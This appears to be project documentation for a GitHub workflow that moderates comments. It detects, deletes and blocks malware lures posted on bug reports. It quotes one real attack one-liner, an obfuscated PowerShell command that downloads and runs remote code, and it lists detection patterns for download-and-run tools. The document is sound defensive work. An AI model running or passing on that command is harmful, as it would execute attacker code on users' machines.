# Comment moderation

The `Comment moderation` workflow (`.github/workflows/comment-moderation.yml`) stops comments that
tell readers to run a command or to download a file. Such comments attack the users who send bug
reports: on 2026-12-08, seven accounts made on the same day posted
`iex (irm ("w{0}nsys.{1}bs" -f "i","s"))` as a "fix" on bug reports from the app (issue #26648).

## What it does

The workflow runs on each new or edited comment on an issue, a pull request or a discussion. The
job starts only when the author is not a bot and GitHub marks the author as `NONE`,
`FIRST_TIME_CONTRIBUTOR` or `FIRST_TIMER`. Other comments make a skipped run that uses no runner.

`scripts/comment-moderation.ts` then:

1. Looks for lures in the comment text: PowerShell download and run (`iex`, `irm`, `iwr`,
   `Invoke-Expression`), encoded PowerShell, a download piped to a shell, `mshta` and other system
   programs that run downloads, "Win+R" or "paste this into PowerShell", links to programs, and
   links to archives on unknown hosts or with a password.
2. Ignores install commands from the hosts in `TRUSTED_HOSTS` and release downloads of
   `nightly-labs` on GitHub, so that `curl -fsSL https://claude.ai/install.sh | bash` is not a lure.
3. Does nothing when the account is 60 days old or older, or when the author has access to the
   repository.
4. Hides a comment with no lure as off-topic. Its author is not blocked, and no warning is posted.
5. Deletes a comment with a lure, blocks the author in the organization, and posts one warning on
   the issue or discussion. Before the delete, the job log gets the comment text as one JSON line
   (`Deleted comment body: "..."`). JSON keeps the text on one line, so it cannot start a workflow
   command.

On the 30 days before 2026-12-08, the rules found 8 of 904 outside comments. All 8 were this attack.

The script never runs the comment text. The job checks out only the script from the default branch.

## Setup

The repository token can hide and delete comments and post the warning. It cannot block users in
the organization. For the block, the workflow needs a GitHub App that is installed on `nightly-labs`
with the organization permission **Blocking users: Read and write** and no other permission:

- Repository variable `MODERATION_APP_CLIENT_ID`: the client ID of the app.
- Repository secret `MODERATION_APP_PRIVATE_KEY`: a private key of the app.

Do not add the permission to the public `OpenBotGit` app: each user who installs it would have to
accept it.

Without the variable, the workflow still deletes the comment and warns, and the run shows a warning
that the author was not blocked.

## Wrong block

1. Unblock the user: `gh api -X DELETE orgs/nightly-labs/blocks/<login>`, or Organization settings >
   Moderation > Blocked users.
2. Find the `Deleted comment body:` line in the log of the workflow run, and post the text again,
   or ask the author to post it again.
3. Delete the warning comment.
4. Add the host of the command to `TRUSTED_HOSTS`, or change the rule, and add the case to
   `scripts/comment-moderation-e2e.ts`.

A useful comment from a new account is hidden as off-topic. To show it, select **Unhide** on the
comment. The next edit of the comment hides it again until the account is 60 days old.

To test a rule change on real comments, save comments as JSON lines with `login`, `html_url` and
`body`, then run `bun scripts/comment-moderation.ts scan <file.jsonl>`. It makes no GitHub call.
